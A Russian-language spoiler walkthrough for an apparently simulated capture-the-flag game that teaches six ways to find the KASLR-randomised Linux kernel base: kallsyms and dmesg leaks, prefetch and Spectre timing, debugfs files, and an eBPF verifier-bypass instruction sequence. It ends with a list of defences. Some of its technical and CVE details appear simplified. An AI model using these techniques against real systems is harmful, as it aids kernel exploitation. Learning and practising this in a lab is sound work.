# Kernel Hunter — Полный Walkthrough

> **SPOILER ALERT**: Этот документ содержит решения всех уровней.
> Рекомендуется сначала попробовать пройти самостоятельно!

---

## Общая информация

**Цель каждого уровня**: Найти базовый адрес ядра Linux (kernel base address).

Ядро загружается по адресу вида `0xffffffff8XXXXXXX`, где `X` — случайные значения из-за KASLR (Kernel Address Space Layout Randomization). KASLR добавляет случайный offset при загрузке, делая адрес непредсказуемым.

**Формат ответа**: 16 hex-цифр, например `0xffffffff81200000`

---

## Level 1: Loose Lips — /proc/kallsyms Leak

### Сценарий
Старая система с `kernel.kptr_restrict=0`. Все адреса символов ядра доступны любому пользователю.

### Решение

1. Проверим настройку безопасности:
```bash
sysctl kernel.kptr_restrict
```
Вывод: `kernel.kptr_restrict = 0` — указатели видны!

2. Читаем таблицу символов:
```bash
cat /proc/kallsyms | head
```

3. Ищем начало ядра (символы `startup_64` или `_text`):
```bash
cat /proc/kallsyms | grep startup_64
```
или
```bash
cat /proc/kallsyms | grep " T _text"
```

4. Видим что-то вроде:
```
ffffffff81200000 T startup_64
ffffffff81200000 T _text
```

5. **Ответ**: `0xffffffff81200000` (ваш адрес будет отличаться из-за KASLR)

### Теория
`/proc/kallsyms` содержит все символы ядра с их адресами. Символы `startup_64` и `_text` находятся в самом начале kernel image, их адрес = kernel base.

---

## Level 2: Chatty Kernel — dmesg Pointer Leak

### Сценарий
`kptr_restrict=1`, поэтому `/proc/kallsyms` показывает нули. Но ядро логирует указатели в dmesg...

### Решение

1. Проверяем, что kallsyms теперь скрыт:
```bash
cat /proc/kallsyms | head
```
Все адреса = `0000000000000000`

2. Смотрим логи ядра:
```bash
dmesg
```

3. Ищем утёкшие адреса (начинаются с `ffffffff8`):
```bash
dmesg | grep ffffffff8
```

4. Находим строки вроде:
```
[    1.234567] usb 1-1: Manufacturer: ffffffff81ac3450
[    2.456789] e1000e: Intel(R) PRO/1000 Network Driver - ffffffff81a80000
```

5. Используем известные offsets для вычисления base:
```bash
offset usb_bus_list
```
Получаем: `usb_bus_list: 0xc23450`

6. Вычисляем kernel base:
```bash
calc 0xffffffff81ac3450 - 0xc23450
```
Результат: `0xffffffff81200000`

7. **Ответ**: Вычисленный адрес

### Формула
```
kernel_base = leaked_address - known_offset
```

### Известные offsets
- `usb_bus_list`: 0xc23450
- `acpi_root`: 0xd10000
- `init_net`: 0xc80000

---

## Level 3: Timing is Everything — Prefetch Side-Channel

### Сценарий
Все информационные утечки закрыты. Но CPU timing не врёт — доступ к mapped страницам быстрее, чем к unmapped.

### Решение

1. Запускаем автоматическое сканирование:
```bash
scan auto
```

Или вручную сканируем диапазон ядра:
```bash
scan 0xffffffff80000000 32
```

2. Смотрим на результаты:
```
0xffffffff80000000: 245 cycles [MISS]
0xffffffff80200000: 238 cycles [MISS]
...
0xffffffff81200000: 52 cycles [HIT]   <-- KERNEL!
0xffffffff81400000: 48 cycles [HIT]
...
0xffffffff83000000: 241 cycles [MISS]
```

3. Первый адрес с низким timing (< 100 cycles) = kernel base

4. Для уточнения можно сделать fine-grained scan:
```bash
scan 0xffffffff81000000 16
```

5. **Ответ**: Первый адрес с cache hit (обычно кратен 0x200000)

### Теория
- **Cache Hit** (~50 cycles): Страница mapped, данные в кэше
- **Cache Miss** (~200+ cycles): Страница unmapped, page fault

KASLR offset кратен 2MB (0x200000), поэтому kernel base заканчивается на `00000` или `200000`.

---

## Level 4: Debug Me — /sys/kernel/debug Infoleak

### Сценарий
Debugfs примонтирован и доступен для чтения. Это файловая система для отладки ядра, содержащая много интересной информации.

### Решение

1. Смотрим содержимое debugfs:
```bash
ls
```

2. Читаем таблицу страниц ядра:
```bash
cat kernel_page_tables
```

3. Находим секцию "Kernel Text Mapping":
```
---[ Kernel Text Mapping ]---
0xffffffff81200000-0xffffffff81c00000      10M  ro x
```

4. Или смотрим PAT memtype list:
```bash
cd x86
cat pat_memtype_list
```
```
write-back @ 0xffffffff81200000  0xffffffff83200000
```

5. Ещё вариант — kprobes:
```bash
cd ../kprobes
cat list
```
```
ffffffff8124f6b0  k  do_sys_open+0x0
```
Вычисляем: `0xffffffff8124f6b0 - 0x4f6b0 = 0xffffffff81200000`

6. **Ответ**: Адрес из kernel_page_tables или вычисленный из kprobes

### Полезные файлы
- `kernel_page_tables` — карта виртуальной памяти
- `x86/pat_memtype_list` — типы памяти с адресами
- `kprobes/list` — точки перехвата с адресами

---

## Level 5: Spectre's Ghost — Cache Timing Side-Channel

### Сценарий
Используем спекулятивное выполнение CPU для утечки данных через кэш.

### Решение

#### Быстрый способ:
```bash
leak 8
```
Это автоматически:
- Обучит branch predictor
- Выполнит 8 циклов атаки
- Восстановит адрес из утёкших байтов

#### Пошаговый способ:

1. Обучаем branch predictor:
```bash
train 5
```

2. Очищаем кэш:
```bash
flush
```

3. Выполняем speculative read:
```bash
speculate 0
```

4. Проверяем какая cache line была затронута:
```bash
probe
```
```
Cache line 129 (0x81) shows faster access!
Leaked byte value: 0x81 = 129
```

5. Повторяем для каждого байта (0-7):
```bash
attack
```

6. После 8 успешных атак собираем адрес из байтов (little-endian):
```
Bytes: 00 00 20 81 ff ff ff ff
Address: 0xffffffff81200000
```

7. **Ответ**: Восстановленный адрес (или aligned версия)

### Теория Spectre
1. Branch predictor обучается на "безопасных" значениях
2. Подаём out-of-bounds индекс
3. CPU спекулятивно читает kernel memory
4. Rollback отменяет результат, но кэш уже изменён
5. Timing-атака на 256 cache lines показывает значение прочитанного байта

---

## Level 6: eBPF Escape — Verifier Bypass

### Сценарий
Финальный босс. eBPF verifier имеет баг в отслеживании 32-битных операций (ALU32). Нужно написать программу, которая пройдёт верификацию, но выполнит OOB read.

### Решение

#### Быстрый способ:
```bash
exploit
verify
run
```

#### Понимание эксплойта:

1. Загружаем готовый exploit:
```bash
exploit
```

Это загружает программу:
```
0: BPF_MOV64_IMM R0, 1        // R0 = 1
1: BPF_ALU32_IMM (LSH) R0, 0  // 32-bit shift by 0 (bug trigger!)
2: BPF_ALU64_IMM (LSH) R0, 32 // R0 = 0x100000000
3: BPF_ALU64_REG (ADD) R0, R1 // R0 = ctx + 0x100000000 (OOB!)
4: BPF_LDX_MEM R0, R0, 0      // Read from OOB address
5: BPF_EXIT                    // Return leaked value
```

2. Проверяем верификатором:
```bash
verify
```
```
Verifier: PASSED
Program is considered safe (but is it?)
```

3. Запускаем:
```bash
run
```
```
[!] KERNEL ADDRESS LEAKED: 0xffffffff81200000
```

4. **Ответ**: Утёкший адрес (aligned к 2MB)

### Баг ALU32 (CVE-2020-8835)

```
BPF_MOV64_IMM R0, 1       // Verifier: R0 = [1, 1]
BPF_ALU32_IMM LSH R0, 0   // Verifier FORGETS upper 32 bits!
                          // Verifier thinks: R0 = [0, 0xffffffff]
BPF_ALU64_IMM LSH R0, 32  // Actual: R0 = 0x100000000
                          // Verifier thinks: R0 is "small"
```

Verifier считает что значение маленькое и разрешает memory access. На самом деле значение огромное и происходит OOB read.

#### Ручное создание программы:
```bash
clear_prog
add BPF_MOV64_IMM 0 1
add BPF_ALU32_IMM 0 0 0 LSH
add BPF_ALU64_IMM 0 32 0 LSH
add BPF_ALU64_REG 0 1 0 ADD
add BPF_LDX_MEM 0 0 0
add BPF_EXIT 0 0
list
verify
run
```

---

## Achievements

| Achievement | Условие |
|-------------|---------|
| Script Kiddie | Пройти Level 1 |
| Leak Hunter | Пройти Level 2 |
| Timing Wizard | Пройти Level 3 |
| eBPF Master | Пройти Level 6 |
| Kernel Whisperer | Пройти все 6 уровней |
| No Training Wheels | Пройти любой уровень без подсказок |
| Speed Demon | Пройти любой уровень менее чем за 60 секунд |
| Full Chain | Пройти все уровни за одну сессию |

---

## Speedrun Tips

### Level 1 (Target: <15s)
```bash
cat /proc/kallsyms | grep startup_64
```
Копируем адрес → Submit

### Level 2 (Target: <30s)
```bash
dmesg | grep ffffffff8
calc <leaked_addr> - 0xc23450
```

### Level 3 (Target: <20s)
```bash
scan auto
```
Первый HIT → Submit

### Level 4 (Target: <15s)
```bash
cat kernel_page_tables
```
Ищем "Kernel Text Mapping" → Submit первый адрес

### Level 5 (Target: <30s)
```bash
leak 8
```
Submit reconstructed address

### Level 6 (Target: <20s)
```bash
exploit
run
```
Submit leaked address

---

## CVE References

| Level | CVE | Год | Описание |
|-------|-----|-----|----------|
| 1 | N/A | <2017 | kptr_restrict default=0 |
| 2 | CVE-2017-5972 | 2017 | dmesg pointer leaks |
| 3 | CVE-2017-1000379 | 2017 | DrK / prefetch timing |
| 4 | N/A | - | debugfs misconfig |
| 5 | CVE-2017-5753/5754 | 2018 | Spectre/Meltdown |
| 6 | CVE-2020-8835 | 2020 | eBPF ALU32 bounds |

---

## Защита от этих атак

1. **kptr_restrict=2** — скрывает указатели даже от root
2. **dmesg_restrict=1** — ограничивает доступ к dmesg
3. **Не монтировать debugfs** в production
4. **KPTI** (Kernel Page Table Isolation) — против Meltdown
5. **Retpoline** — против Spectre
6. **kernel.unprivileged_bpf_disabled=1** — отключает eBPF для обычных пользователей
7. **Обновления ядра** — патчи для всех CVE

---

*Happy Hunting!*
